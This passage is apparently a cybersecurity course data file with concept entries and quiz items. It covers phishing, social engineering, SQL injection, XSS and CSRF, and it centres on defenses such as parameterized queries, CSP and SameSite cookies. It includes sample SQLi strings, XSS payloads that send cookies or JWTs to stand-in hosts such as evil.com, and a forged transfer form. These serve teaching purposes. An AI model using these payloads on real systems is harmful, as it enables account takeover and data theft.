            id: "qr-spy-1",
            type: "Conceptual",
            question: "Does browsing exclusively over HTTPS protect a user's passwords from a keylogger installed on their laptop?",
            answer: "No.",
            explanation: "HTTPS encrypts data in transit on the network, whereas a keylogger captures keystrokes directly from the OS/browser before encryption."
          },
          {
            id: "qr-spy-2",
            type: "Scenario",
            question: "Which CIA pillar is most directly compromised by covert spyware and adware telemetry harvesting?",
            answer: "Confidentiality.",
            explanation: "Spyware's goal is unauthorized observation and exfiltration of private data rather than encrypting or altering it."
          }
        ]
      },
      {
        id: "sec-phishing",
        title: "Phishing (Spear, Whaling & AiTM Proxies)",
        difficulty: "Beginner",
        estimatedReadMins: 5,
        subtopic: "Malware & Human Threats",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Phishing is a deceptive electronic communication attack (via email, SMS/Smishing, voice/Vishing, or QR codes/Quishing) that impersonates a trusted brand or colleague to steal credentials, session cookies, or money.",
        whyItExists:
          "Exploiting human urgency and trust is dramatically cheaper than discovering a zero-day remote code execution exploit against hardened servers.",
        howItWorks:
          "1. **Lure Variants**: Bulk Phishing (generic spray), **Spear Phishing** (tailored to a specific employee/team using OSINT), **Whaling** (targeting C-suite executives/CFOs for wire fraud), **Smishing/Vishing** (SMS/voice).\n2. **Lookalike Infrastructure**: Typosquatted domains (`rnicrosoft.com`, `paypa1.com`) with valid DV HTTPS certificates.\n3. **Adversary-in-the-Middle (AiTM) Proxy**: Reverse-proxies the real login page, stealing BOTH the password AND the resulting post-MFA session cookie!",
        keyDetails: [
          "Email authentication trio stops domain spoofing: **SPF** (authorized sender IPs), **DKIM** (cryptographic domain signature), **DMARC** (policy `reject` + alignment).",
          "Valid HTTPS padlock does NOT mean a site isn't phishing—attackers get free Let's Encrypt certs for lookalike domains.",
          "Only **FIDO2/WebAuthn** (origin-bound MFA) defeats real-time AiTM phishing proxies."
        ],
        workedExample: {
          title: "Real-Time AiTM Phishing Bypassing TOTP MFA",
          scenario:
            "Employee clicks `https://login.corp-sso-auth.com` (`corp-sso-auth.com` != `corp.com`), enters password and 6-digit TOTP.",
          expectedOutcome:
            "The attacker's Evilginx-style reverse proxy forwards the password and TOTP to the real `login.corp.com` in milliseconds, intercepts the valid `Set-Cookie: session=...` response, and takes over the session—unless FIDO2 origin binding or DMARC quarantine blocked the attack first."
        },
        visual: {
          title: "AiTM Phishing Proxy Stealing Credentials + Session Cookie",
          caption: "Reverse-proxy phishing intercepts both TOTP codes and post-MFA session cookies.",
          spec: {
            kind: "sequence",
            actors: ["Victim Browser", "Phishing Proxy (evil.com)", "Real IdP (corp.com)"],
            messages: [
              { step: 1, from: 0, to: 1, label: "Email link -> POST password + TOTP", tone: "warn" },
              { step: 2, from: 1, to: 2, label: "Relay password + TOTP to Real IdP", tone: "error" },
              { step: 3, from: 2, to: 1, label: "200 OK + Set-Cookie: session=xyz", note: "Attacker captures cookie!", tone: "error" },
              { step: 4, from: 1, to: 0, label: "Redirect victim -> Account compromised", tone: "error" }
            ]
          },
          components: [
            { label: "Lookalike Domain (evil.com)", desc: "May still show a valid HTTPS padlock via DV certificate." },
            { label: "AiTM Reverse Proxy", desc: "Relays credentials live so short-lived TOTP/SMS codes still work for the attacker." },
            { label: "Captured Session Cookie", desc: "Grants full authenticated access without needing MFA again." }
          ],
          walkthroughSteps: [
            "Victim opens a phishing link to `evil.com` and submits username, password, and 6-digit TOTP.",
            "The AiTM proxy immediately forwards those credentials to the legitimate `corp.com` IdP.",
            "`corp.com` returns a valid session cookie to the proxy, which hijacks the cookie while redirecting the victim."
          ]
        },
        examples: [
          {
            title: "Strict DMARC + SPF DNS Record Blocking Domain Spoofing",
            description: "Instructs receiving mail servers to reject unauthenticated emails pretending to be `corp.com`.",
            language: "text",
            code: "_dmarc.corp.com.  IN TXT  \"v=DMARC1; p=reject; rua=mailto:dmarc@corp.com; adkim=s; aspf=s\"",
            output: "Spoofed mail claiming From: ceo@corp.com without valid DKIM/SPF -> Rejected at SMTP gateway"
          }
        ],
        comparisonTable: {
          title: "Phishing Variants",
          headers: ["Variant", "Channel / Target", "Key Trait"],
          rows: [
            ["Bulk Phishing", "Mass email", "Generic 'Verify your bank account'"],
            ["Spear Phishing", "Targeted email", "Personalized via LinkedIn/OSINT"],
            ["Whaling", "C-suite / Finance", "High-value BEC / wire transfer fraud"],
            ["Smishing / Vishing", "SMS / Phone call", "Fake courier/IT helpdesk OTP lure"]
          ]
        },
        complexity: {
          notes: "Email gateway SPF/DKIM/DMARC verification adds minimal O(1) DNS + signature latency."
        },
        prosCons: {
          advantages: [
            "SPF + DKIM + DMARC (`p=reject`) + FIDO2 Passkeys eliminate both direct domain spoofing and AiTM credential replay"
          ],
          disadvantages: [
            "Security awareness training alone cannot achieve 0% click rates under realistic spear phishing"
          ],
          useCases: [
            "Enterprise email gateway hardening and phishing-resistant MFA rollout"
          ]
        },
        examPoints: [
          "**Spear Phishing** = targeted individuals; **Whaling** = high-profile executives/VIPs; **Smishing** = SMS; **Vishing** = Voice.",
          "**SPF + DKIM + DMARC** authenticate sender domains to stop email spoofing.",
          "An HTTPS padlock on a typosquatted domain does NOT mean the site is legitimate—always inspect the exact domain name and use **FIDO2/WebAuthn**."
        ],
        relatedConceptIds: ["sec-social-engineering", "sec-mfa", "sec-session-hijacking"],
        quickRevision: [
          {
            id: "qr-phish-1",
            type: "Comparison",
            question: "Distinguish Spear Phishing from Whaling.",
            answer: "Spear phishing targets specific individuals or departments using tailored research; Whaling is spear phishing aimed specifically at top executives (CEO/CFO).",
            explanation: "Whaling attacks often impersonate board members or vendors to authorize urgent wire transfers (Business Email Compromise)."
          },
          {
            id: "qr-phish-2",
            type: "Technical",
            question: "Which three DNS-based email security standards work together to block exact-domain email spoofing?",
            answer: "SPF, DKIM, and DMARC.",
            explanation: "SPF authorizes sending IPs, DKIM cryptographically signs headers/body, and DMARC enforces alignment and `reject`/`quarantine` policy."
          }
        ]
      },
      {
        id: "sec-social-engineering",
        title: "Social Engineering & Psychological Triggers",
        difficulty: "Beginner",
        estimatedReadMins: 4,
        subtopic: "Malware & Human Threats",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Social engineering is the psychological manipulation of humans into divulging confidential information, bypassing security procedures, or performing unauthorized actions—exploiting human trust rather than technical software bugs.",
        whyItExists:
          "Even air-gapped networks and 256-bit AES encryption collapse if an employee holds open a badge door for a stranger or resets an executive's MFA token over a persuasive helpdesk phone call.",
        howItWorks:
          "1. **Reconnaissance (OSINT)**: Gather org charts, vendor names, badge formats, and vacation schedules from LinkedIn/social media.\n2. **Psychological Levers**: Exploit **Urgency** ('account locks in 10 mins'), **Authority** ('this is the VP of Ops'), **Fear/Scarcity**, or **Reciprocity/Helpfulness**.\n3. **Techniques**:\n   - **Pretexting**: Inventing a plausible identity/scenario (fake IT auditor or vendor).\n   - **Baiting**: Leaving malware-laden USB drives labeled `Q4_Layoffs_List` in a parking lot.\n   - **Tailgating / Piggybacking**: Following an authorized employee through a badge-locked door.\n   - **Shoulder Surfing / Dumpster Diving**: Reading screens/sticky notes or recovering unshredded printouts.",
        keyDetails: [
          "Pretexting creates a fabricated story/persona to extract secrets (e.g., convincing helpdesk to bypass MFA).",
          "Baiting exploits curiosity or greed (dropped USB sticks or fake free software downloads).",
          "Technical/Procedural defenses: Out-of-band verification callbacks for wire/MFA resets, disabling USB auto-mount, badge turnstiles, and clean-desk/shredding policies."
        ],
        workedExample: {
          title: "Helpdesk Pretexting & MFA Reset Defense",
          scenario:
            "Caller claims to be a traveling VP locked out before a board call and demands the IT helpdesk immediately register a new phone number for MFA.",
          expectedOutcome:
            "Without verification, Authority + Urgency tricks the agent into handing over the VP's account. With strict SOP, the agent requires an **out-of-band video check + manager approval** using the directory's pre-registered number—thwarting the pretext."
        },
        visual: {
          title: "Social Engineering Attack Vectors & Countermeasures",
          caption: "Psychological triggers bypass technical perimeters unless countered by verification SOPs.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "pre", title: "Pretexting", subtitle: "Fake Authority/Urgency", items: ["Fake IT / Vendor call", "Control: Callback SOP"], tone: "warn" },
              { id: "bait", title: "Baiting", subtitle: "Curiosity / Greed", items: ["Parking-lot USB stick", "Control: Disable USB storage"], tone: "error" },
              { id: "tail", title: "Tailgating", subtitle: "Politeness / Physical", items: ["Follow through badge door", "Control: Turnstiles + Badge"], tone: "accent" },
              { id: "shld", title: "Shoulder Surfing", subtitle: "Visual Observation", items: ["Watch PIN / screen", "Control: Privacy filters"], tone: "neutral" }
            ],
            links: [
              { from: "pre", to: "bait", label: "Human Exploitation" },
              { from: "bait", to: "tail", label: "Physical & Digital" },
              { from: "tail", to: "shld", label: "Bypass Controls" }
            ]
          },
          components: [
            { label: "Pretexting", desc: "Fabricated scenario persuading staff to break procedure or leak credentials." },
            { label: "Baiting", desc: "Physical or digital trap exploiting curiosity (dropped USB, free prize)." },
            { label: "Tailgating", desc: "Physical access bypass by following an authorized badge holder." }
          ],
          walkthroughSteps: [
            "Attackers pick an angle—fabricated authority (Pretexting), dropped USB curiosity (Baiting), or physical entry (Tailgating).",
            "Each exploits natural human instincts (helpfulness, urgency, fear) to bypass firewalls and passwords.",
            "Organizations defeat these through rigid verification SOPs (never waive MFA checks for VIP urgency), USB blocks, and physical mantraps."
          ]
        },
        examples: [
          {
            title: "Linux udev Rule Blocking Unauthorized USB Mass Storage (Anti-Baiting)",
            description: "Neutralizes dropped-USB baiting attacks at the OS hardware layer.",
            language: "bash",
            code: "# /etc/udev/rules.d/99-block-usb-storage.rules\nACTION==\"add\", SUBSYSTEMS==\"usb\", ENV{ID_USB_INTERFACES}==\"*:0806*\", ATTR{authorized}=\"0\"",
            output: "Unknown USB flash drives found in parking lot fail to mount on corporate laptops"
          }
        ],
        complexity: {
          notes: "Bypasses algorithmic security entirely by targeting human decision loops."
        },
        prosCons: {
          advantages: [
            "Pairing technical guardrails (USB disable, FIDO2, callback SOPs) with blameless reporting culture sharply lowers success rates"
          ],
          disadvantages: [
            "Zero-trust technical controls can be undercut if staff feel pressured by executive urgency to grant exceptions"
          ],
          useCases: [
            "Helpdesk identity-proofing SOPs, physical security, and red-team phishing drills"
          ]
        },
        examPoints: [
          "**Pretexting** = fabricated scenario/persona; **Baiting** = tempting trap (USB drop); **Tailgating/Piggybacking** = following through physical doors; **Quid Pro Quo** = offering fake IT help in exchange for credentials.",
          "Tailgating (without holder's knowledge) vs Piggybacking (with holder's unwitting consent, e.g., holding the door politely).",
          "Mandatory **out-of-band callback verification** stops urgent executive impersonation / MFA reset fraud."
        ],
        relatedConceptIds: ["sec-phishing", "sec-mfa", "sec-trojan"],
        quickRevision: [
          {
            id: "qr-se-1",
            type: "Comparison",
            question: "How does Baiting differ from Pretexting?",
            answer: "Baiting relies on curiosity or greed (such as leaving an infected USB stick labeled `Salaries.xlsx`), whereas Pretexting uses an invented story/persona to persuade someone into divulging info.",
            explanation: "In baiting, the victim takes the bait on their own; in pretexting, the attacker actively engages the victim with a plausible lie."
          },
          {
            id: "qr-se-2",
            type: "Scenario",
            question: "An attacker carrying heavy boxes asks an employee to hold open a badge-protected server room door. What physical social engineering tactic is this?",
            answer: "Piggybacking (a form of Tailgating with consent).",
            explanation: "Politeness induces the employee to bypass badge authentication for an unauthorized entrant."
          }
        ]
      }
    ]
  },
  {
    id: "sec-t-attacks",
    title: "Web & Network Attacks (OWASP)",
    moduleId: "sec-mod-attacks",
    moduleTitle: "Module 4 · Web & Network Attacks (OWASP)",
    summary:
      "Mechanism, payload dissection, and root-cause mitigations for critical web and network attacks: SQL Injection, XSS, CSRF, DoS, DDoS, Man-in-the-Middle, DNS Spoofing, and Session Hijacking.",
    concepts: [
      {
        id: "sec-sql-injection",
        title: "SQL Injection (SQLi)",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "OWASP Web Injection & Session Attacks",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "SQL Injection (SQLi) is a code-injection vulnerability occurring when untrusted user input is concatenated directly into a dynamic SQL string, allowing the input to break out of the data context and alter the database query's syntax and logic.",
        whyItExists:
          "When developers build SQL via string interpolation (`\"SELECT ... WHERE user='\" + input + \"'\"`), the database parser cannot distinguish between the developer's intended SQL commands and attacker-supplied SQL keywords.",
        howItWorks:
          "1. **In-Band (Classic / UNION)**: Input like `' OR '1'='1' --` bypasses login checks, or `' UNION SELECT username, pw_hash FROM users --` dumps entire tables into the HTTP response.\n2. **Error-Based**: Malformed quotes trigger verbose DB stack traces leaking schema/table names.\n3. **Blind (Boolean / Time-Based)**: When errors and rows are hidden, payloads like `' AND SLEEP(5) --` infer secrets bit-by-bit via response timing.\n4. **Root-Cause Fix**: **Parameterized Queries (Prepared Statements)** compile the SQL AST first and bind user input strictly as typed data literals—never executable syntax.",
        keyDetails: [
          "**Prepared Statements / Parameterized Queries** are the #1 root-cause fix (never rely solely on regex blacklists or WAFs).",
          "Secondary defenses: Least-privilege DB accounts (no `DROP` or `xp_cmdshell`), generic error pages, and strict type casting.",
          "ORM frameworks are safe ONLY when using bound parameters—raw string methods like `execute(f\"SELECT ... {x}\")` remain vulnerable."
        ],
        workedExample: {
          title: "Authentication Bypass Payload vs Parameterized Binding",
          scenario:
            "Vulnerable query: `SELECT id FROM users WHERE email = '${email}' AND pw = '${pw}'`. Attacker submits `email = \"admin@corp.com' -- \"`.",
          expectedOutcome:
            "Concatenated SQL becomes `SELECT id FROM users WHERE email = 'admin@corp.com' -- ' AND pw = '...'`. The `--` comments out the password check completely, logging the attacker in as admin! Parameterized binding treats `'admin@corp.com' -- ` as a literal string value that matches zero rows."
        },
        visual: {
          title: "SQLi String Concatenation vs Prepared Statement AST Separation",
          caption: "Parameterized queries keep user input inside a bound data slot so quotes cannot alter SQL syntax.",
          spec: {
            kind: "table-transform",
            beforeTitle: "Vulnerable String Concatenation (Data Becomes Code)",
            beforeHeaders: ["Input email", "Resulting SQL Executed by DB", "Outcome"],
            beforeRows: [
              ["alice@corp.com", "SELECT * FROM users WHERE email='alice@corp.com' AND pw='x'", "Normal check"],
              ["admin' -- ", "SELECT * FROM users WHERE email='admin' -- ' AND pw='x'", "BYPASS! Password check commented out"]
            ],
            afterTitle: "Parameterized Query / Prepared Statement (Safe)",
            afterTables: [
              {
                name: "SQL Parsed First; Input Bound Strictly as Data Literal",
                headers: ["Compiled SQL Template", "Bound Parameter $1", "Outcome"],
                rows: [
                  ["SELECT * FROM users WHERE email = $1 AND pw = $2", "\"admin' -- \"", "Searches literal email \"admin' -- \" -> 0 rows (Safe!)"]
                ]
              }
            ]
          },
          components: [
            { label: "String Concatenation", desc: "Database parses attacker's single quote `'` and `--` comment as executable SQL grammar." },
            { label: "Prepared Statement ($1, $2)", desc: "Query structure is pre-compiled; parameter values can NEVER introduce new SQL clauses." },
            { label: "Comment Injection (--)", desc: "Truncates trailing `AND pw = ...` authorization checks in vulnerable queries." }
          ],
          walkthroughSteps: [
            "Attacker supplies `admin' -- ` in the email field.",
            "With string concatenation, `'` closes the string literal and `--` comments out `AND pw = ...`, granting unauthorized login.",
            "With a Prepared Statement (`WHERE email = $1`), the DB searches literally for an account named `admin' -- ` and rejects the login."
          ]
        },
        examples: [
          {
            title: "Vulnerable vs Parameterized SQL in Python (`psycopg`/`sqlite3`)",
            description: "Always pass parameters as a separate tuple, never f-strings.",
            language: "python",
            code: "# VULNERABLE:\n# cur.execute(f\"SELECT id FROM users WHERE email = '{email}'\")\n\n# SAFE (Parameterized Query):\ncur.execute(\"SELECT id FROM users WHERE email = %s AND pw_hash = %s\", (email, pw_hash))",
            output: "Input \"' OR 1=1 --\" is treated purely as string literal -> zero injection"
          }
        ],
        complexity: {
          notes: "Prepared statements are actually faster for repeated queries because the DB caches the compiled query execution plan."
        },
        prosCons: {
          advantages: [
            "Prepared statements eliminate SQLi completely at the parser boundary",
            "Least-privilege DB roles limit impact if an obscure legacy endpoint is missed"
          ],
          disadvantages: [
            "Dynamic table/column names (`ORDER BY col`) cannot use value placeholders and require strict allowlist validation"
          ],
          useCases: [
            "Every backend SQL query, ORM raw query, and stored procedure"
          ]
        },
        examPoints: [
          "Root-cause fix for SQL Injection: **Parameterized Queries (Prepared Statements)**—NOT client-side JS validation or regex filtering.",
          "For dynamic identifiers like `ORDER BY` column names or `ASC/DESC`, use a strict **allowlist** (`if col in {'price', 'date'}`).",
          "Classic SQLi authentication bypass uses `' OR 1=1 --` or `admin' --`."
        ],
        relatedConceptIds: ["sec-xss", "sec-authorization", "sec-cia-triad"],
        quickRevision: [
          {
            id: "qr-sqli-1",
            type: "Technical",
            question: "Why do Prepared Statements (Parameterized Queries) prevent SQL Injection completely?",
            answer: "The database compiles the SQL query syntax before receiving parameters, treating bound inputs strictly as data values rather than SQL keywords.",
            explanation: "Even quotes, `UNION`, or `--` inside a parameter cannot alter the already-parsed query AST."
          },
          {
            id: "qr-sqli-2",
            type: "Scenario",
            question: "A developer adds a regex blocking `SELECT` and `UNION` to stop SQLi, yet an attacker still bypasses login with `' OR 1=1 #`. Why?",
            answer: "Blacklist filtering misses alternate syntax and case/comment tricks; only parameterized queries separate code from data.",
            explanation: "Blacklists are notoriously incomplete (`SeLeCt`, `/**/`, hex encoding); they are never an acceptable primary SQLi defense."
          }
        ]
      },
      {
        id: "sec-xss",
        title: "Cross-Site Scripting (XSS)",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "OWASP Web Injection & Session Attacks",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Cross-Site Scripting (XSS) is a client-side injection flaw where an application embeds untrusted input into a web page without proper context-aware output encoding, allowing attackers to execute arbitrary JavaScript inside the victim's browser under the trusted site's origin.",
        whyItExists:
          "Because the injected script executes inside the victim's browser on the real origin (e.g., `app.bank.com`), it bypasses the Same-Origin Policy (SOP) and can read non-HttpOnly cookies, scrape tokens, or send authenticated API calls as the victim.",
        howItWorks:
          "1. **Stored (Persistent) XSS**: Malicious payload (`<script>fetch('https://evil.com?c='+document.cookie)</script>`) is saved in the database (e.g., forum comment) and fires for every user who views the page.\n2. **Reflected XSS**: Payload lives inside a crafted URL parameter (`?q=<img src=x onerror=alert(1)>`) and bounces back immediately in the server's HTML response.\n3. **DOM-Based XSS**: Client-side JS reads `location.hash` or `location.search` and writes it directly into unsafe sinks like `element.innerHTML` without contacting the server.\n4. **Defenses**: Context-aware **Output Encoding** (`textContent`, React JSX escaping, HTML entity encoding), **`HttpOnly` cookies** (blocks JS `document.cookie`), and **Content Security Policy (CSP)**.",
        keyDetails: [
          "3 XSS types: **Stored** (saved in DB, highest impact), **Reflected** (via crafted link), **DOM-based** (client JS sink like `innerHTML`).",
          "Output encoding (`<` -> `&lt;`, `\"` -> `&quot;`) renders scripts inert; `textContent` is safe, `innerHTML` is dangerous.",
          "`HttpOnly` cookie flag prevents stolen `document.cookie`, though XSS can still make authenticated `fetch()` calls on the victim's behalf; **CSP** blocks inline/unauthorized scripts."
        ],
        workedExample: {
          title: "Stored XSS Exfiltrating LocalStorage Token vs Output Encoding + CSP",
          scenario:
            "A support portal renders ticket titles using `div.innerHTML = ticket.title`. Attacker submits title `<img src=x onerror=\"fetch('https://evil.test/steal?t='+localStorage.jwt)\">`.",
          expectedOutcome:
            "When an admin opens the ticket queue, the broken `img` triggers `onerror`, executing attacker JS inside the admin's session and exfiltrating their JWT! Switching to `div.textContent = ticket.title` + `Content-Security-Policy: script-src 'self'` renders the literal string harmlessly."
        },
        visual: {
          title: "Stored XSS Execution Flow Across Victim Browser",
          caption: "Malicious script saved by attacker executes inside every viewing victim's trusted origin.",
          spec: {
            kind: "sequence",
            actors: ["Attacker", "Web Server / DB", "Admin Victim Browser"],
            messages: [
              { step: 1, from: 0, to: 1, label: "POST comment: <img src=x onerror=steal()>", tone: "error" },
              { step: 2, from: 1, to: 1, label: "Stored unescaped in DB", tone: "warn" },
              { step: 3, from: 2, to: 1, label: "GET /tickets (authenticated admin)", tone: "accent" },
              { step: 4, from: 1, to: 2, label: "200 OK renders raw <img onerror=...> HTML", tone: "error" },
              { step: 5, from: 2, to: 0, label: "JS executes in origin -> leaks token/actions", note: "Blocked by textContent + CSP", tone: "error" }
            ]
          },
          components: [
            { label: "Unescaped Storage/Render", desc: "Server or DOM inserts untrusted string as executable HTML markup." },
            { label: "Trusted Origin Execution", desc: "Browser treats attacker JS as coming from `app.bank.com` (bypasses SOP)." },
            { label: "Output Encoding + CSP", desc: "Neutralizes markup via `textContent`/escaping and restricts script origins." }
          ],
          walkthroughSteps: [
            "Attacker submits a payload like `<img src=x onerror=steal()>` into a stored profile or comment field.",
            "When the Admin loads the page, the server returns the unescaped tag inside trusted HTML.",
            "The Admin's browser executes the payload under the site's origin—unless output encoding renders it as plain text and CSP blocks inline handlers."
          ]
        },
        examples: [
          {
            title: "Safe DOM Rendering + Strict CSP Header",
            description: "Replacing `innerHTML` with `textContent` and enforcing Content-Security-Policy.",
            language: "text",
            code: "// Safe JS DOM sink:\nel.textContent = userComment;   // NEVER el.innerHTML = userComment\n\n// HTTP Response Header:\nContent-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none';",
            output: "Payload \"<script>alert(1)</script>\" displays harmlessly as literal text"
          }
        ],
        comparisonTable: {
          title: "Stored vs Reflected vs DOM XSS",
          headers: ["XSS Type", "Where Payload Lives", "Delivery Mechanism", "Scope"],
          rows: [
            ["Stored XSS", "Server Database", "Normal page visit by any victim", "Mass / All viewers"],
            ["Reflected XSS", "HTTP Request (URL/Query)", "Victim must click crafted malicious link", "Per-click victim"],
            ["DOM-Based XSS", "Client URL/Storage -> JS Sink", "Browser JS reads `location.*` -> `innerHTML`", "Client-side (server never sees)"]
          ]
        },
        complexity: {
          notes: "Context-aware HTML escaping adds O(n) character pass during template rendering."
        },
        prosCons: {
          advantages: [
            "Modern frameworks (React/Angular) auto-escape text nodes by default (unless `dangerouslySetInnerHTML` is abused)"
          ],
          disadvantages: [
            "Rich-text HTML editors require specialized sanitizers (DOMPurify) because raw escaping breaks formatting"
          ],
          useCases: [
            "Defended via output encoding, `HttpOnly` session cookies, DOMPurify, and strict CSP"
          ]
        },
        examPoints: [
          "XSS targets the **victim's browser** executing attacker JS on the trusted site; SQLi targets the **backend database**.",
          "Primary defense against XSS: **Context-aware Output Encoding** + **CSP** (`script-src 'self'`).",
          "`HttpOnly` cookies prevent `document.cookie` theft via XSS, whereas `SameSite` cookies defend against CSRF."
        ],
        relatedConceptIds: ["sec-csrf", "sec-session-hijacking", "sec-sql-injection"],
        quickRevision: [
          {
            id: "qr-xss-1",
            type: "Comparison",
            question: "How does DOM-based XSS differ from Stored and Reflected XSS?",
            answer: "In DOM-based XSS, the vulnerability exists entirely in client-side JavaScript (e.g., writing `location.search` into `innerHTML`) without the server echoing the payload.",
            explanation: "Server-side WAFs or server template escaping cannot prevent DOM-based XSS if client JS uses unsafe sinks."
          },
          {
            id: "qr-xss-2",
            type: "Technical",
            question: "Does setting the `HttpOnly` flag on a session cookie completely prevent XSS attacks?",
            answer: "No—`HttpOnly` prevents `document.cookie` from reading the cookie, but injected XSS scripts can still perform authenticated API calls (`fetch`) inside the victim's browser.",
            explanation: "You still need context-aware output encoding and Content Security Policy (CSP) to stop XSS execution itself."
          }
        ]
      },
      {
        id: "sec-csrf",
        title: "Cross-Site Request Forgery (CSRF)",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "OWASP Web Injection & Session Attacks",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Cross-Site Request Forgery (CSRF) is an attack that tricks an already-authenticated user's browser into silently submitting an unintended state-changing request (such as transferring funds or changing an email) to a trusted web app where the user holds an active session cookie.",
        whyItExists:
          "Browsers automatically attach domain cookies to cross-site HTTP requests (`<form action=...>`, `<img>`, `<script>`); if the server authenticates requests solely via cookies, it cannot tell whether the user intentionally clicked 'Transfer' or visited an evil blog.",
        howItWorks:
          "1. Victim logs into `bank.com`, storing session cookie `sid=abc123`.\n2. Without logging out, victim visits `evil-blog.com`.\n3. `evil-blog.com` contains a hidden auto-submitting HTML form: `<form action=\"https://bank.com/transfer\" method=\"POST\"><input name=\"to\" value=\"attacker\"><input name=\"amt\" value=\"5000\"></form>`.\n4. Victim's browser automatically attaches `Cookie: sid=abc123` to the `POST`.\n5. `bank.com` sees a valid cookie and executes the transfer!\n6. **Defenses**: Unpredictable **Anti-CSRF Tokens** (Synchronizer Token Pattern—attacker cannot read it due to SOP), **`SameSite=Lax/Strict` cookies**, and re-authentication for sensitive actions.",
        keyDetails: [
          "XSS vs CSRF: **XSS** exploits the user's trust in a site (injects JS *into* `bank.com`); **CSRF** exploits the site's trust in the user's browser (forges requests *from* `evil.com`).",
          "`SameSite=Strict` blocks cookies on ALL cross-site requests; `SameSite=Lax` (modern browser default) blocks cookies on cross-site `POST` forms while allowing top-level `GET` links.",
          "Apps sending auth via explicit `Authorization: Bearer <JWT>` headers (not cookies) are naturally immune to CSRF because browsers never auto-attach custom headers cross-site."
        ],
        workedExample: {
          title: "Forged Bank Transfer Blocked by Anti-CSRF Token & SameSite Cookie",
          scenario:
            "`evil.com` auto-submits `POST https://bank.com/api/email` with `email=hacker@evil.com` using the victim's active session.",
          expectedOutcome:
            "Without defense, browser attaches `sid=abc123` and changes the victim's email. With `Set-Cookie: sid=abc123; SameSite=Lax; HttpOnly` + hidden form `csrf_token=<random>`, the browser withholds the cookie on cross-site POST and `evil.com` cannot guess `csrf_token`—so `bank.com` returns `403 Forbidden`."
        },
        visual: {
          title: "CSRF Cross-Site Forged Request Sequence",
          caption: "Browser auto-attaches bank.com cookies unless blocked by SameSite and Anti-CSRF tokens.",
          spec: {
            kind: "sequence",
            actors: ["Victim Browser", "Evil Site (evil.com)", "Bank Server (bank.com)"],
            messages: [
              { step: 1, from: 0, to: 2, label: "Login -> Set-Cookie: sid=abc123", tone: "success" },
              { step: 2, from: 0, to: 1, label: "Visit evil.com (while logged in)", tone: "warn" },
              { step: 3, from: 1, to: 0, label: "Auto-submit hidden POST to bank.com/transfer", tone: "error" },
              { step: 4, from: 0, to: 2, label: "POST /transfer + Auto-Cookie: sid=abc123", note: "Missing csrf_token!", tone: "error" },
              { step: 5, from: 2, to: 0, label: "CSRF Defense: Verify csrf_token / SameSite -> 403", tone: "success" }
            ]
          },
          components: [
            { label: "Auto-Attached Cookie", desc: "Root cause: browsers send session cookies automatically even when triggered from `evil.com`." },
            { label: "Hidden Auto-Form", desc: "Submits state-changing POST without victim interaction." },
            { label: "Anti-CSRF Token + SameSite", desc: "Proves request originated from a genuine `bank.com` page." }
          ],
          walkthroughSteps: [
            "Victim authenticates to `bank.com` and receives a session cookie (`sid=abc123`).",
            "Victim visits `evil.com`, which silently triggers a hidden `POST https://bank.com/transfer` form.",
            "Normally the browser attaches `sid=abc123`; however, `SameSite=Lax` strips the cookie and the missing secret `csrf_token` causes `bank.com` to reject the forged request with 403."
          ]
        },
        examples: [
          {
            title: "Hardened Session Cookie + CSRF Token Validation",
            description: "Defense-in-depth combining `SameSite=Lax` cookie attributes with server-side CSRF token check.",
            language: "python",
            code: "# Cookie flags:\nresp.set_cookie(\"sid\", token, httponly=True, secure=True, samesite=\"Lax\")\n\n# POST handler verification:\nif not hmac.compare_digest(request.form.get(\"csrf_token\", \"\"), session[\"csrf_token\"]):\n    abort(403)",
            output: "Cross-site form POST from evil.com lacks valid csrf_token -> 403 Forbidden"
          }
        ],
        comparisonTable: {
          title: "XSS vs CSRF",
          headers: ["Dimension", "XSS", "CSRF"],
          rows: [
            ["Trust Exploited", "User's trust in the vulnerable website", "Website's trust in the victim's browser"],
            ["Code Execution?", "Yes (runs attacker JS on target origin)", "No (forges HTTP requests only; cannot read responses)"],
            ["Primary Defense", "Output Encoding + CSP", "Anti-CSRF Tokens + `SameSite` Cookie"],
            ["Bypasses CSRF Token?", "Yes (XSS can read the token!)", "N/A"]
          ]
        },
        complexity: {
          notes: "Per-session/per-form CSRF token check is O(1) constant-time comparison."
        },
        prosCons: {
          advantages: [
            "`SameSite=Lax` + Synchronizer CSRF tokens eliminate cross-site form forgery cleanly",
            "Note: Do NOT use GET requests for state changes (deletes/transfers)"
          ],
          disadvantages: [
            "If the site ALSO has XSS, an attacker's JS can read the anti-CSRF token and bypass CSRF protection!"
          ],
          useCases: [
            "Cookie-authenticated web apps, banking portals, admin dashboards"
          ]
        },
        examPoints: [
          "CSRF relies on **automatic browser cookie attachment**; APIs using `Authorization: Bearer` headers (not cookies) are immune to classic CSRF.",
          "Primary CSRF defenses: **Anti-CSRF Synchronizer Tokens** and **`SameSite=Strict/Lax` cookie flag**.",
          "Exam trap: `HttpOnly` stops XSS cookie reading—it does **NOT** stop CSRF (browsers still send `HttpOnly` cookies automatically!)."
        ],
        relatedConceptIds: ["sec-xss", "sec-session-hijacking", "sec-authentication"],
        quickRevision: [
          {
            id: "qr-csrf-1",
            type: "Conceptual",
            question: "Does marking a session cookie as `HttpOnly` protect an application against CSRF attacks?",
            answer: "No.",
            explanation: "`HttpOnly` only blocks JavaScript (`document.cookie`) from reading the cookie; the browser still attaches it automatically on cross-site requests. Use `SameSite=Lax/Strict` and Anti-CSRF tokens."
          },
          {
            id: "qr-csrf-2",
            type: "Comparison",
            question: "Can an attacker use CSRF to steal private messages from a victim's inbox?",
            answer: "No—CSRF is a blind 'write/action' attack; Same-Origin Policy blocks `evil.com` from reading the response.",
            explanation: "CSRF triggers unwanted state-changing actions (like changing an email or transferring money), whereas XSS can read responses."
          }
        ]
      },
      {
        id: "sec-dos",
        title: "Denial of Service (DoS)",
        difficulty: "Beginner",
        estimatedReadMins: 5,
        subtopic: "Network & Infrastructure Attacks",
        syllabusTags: ["Information & Cyber Security (10%)"],
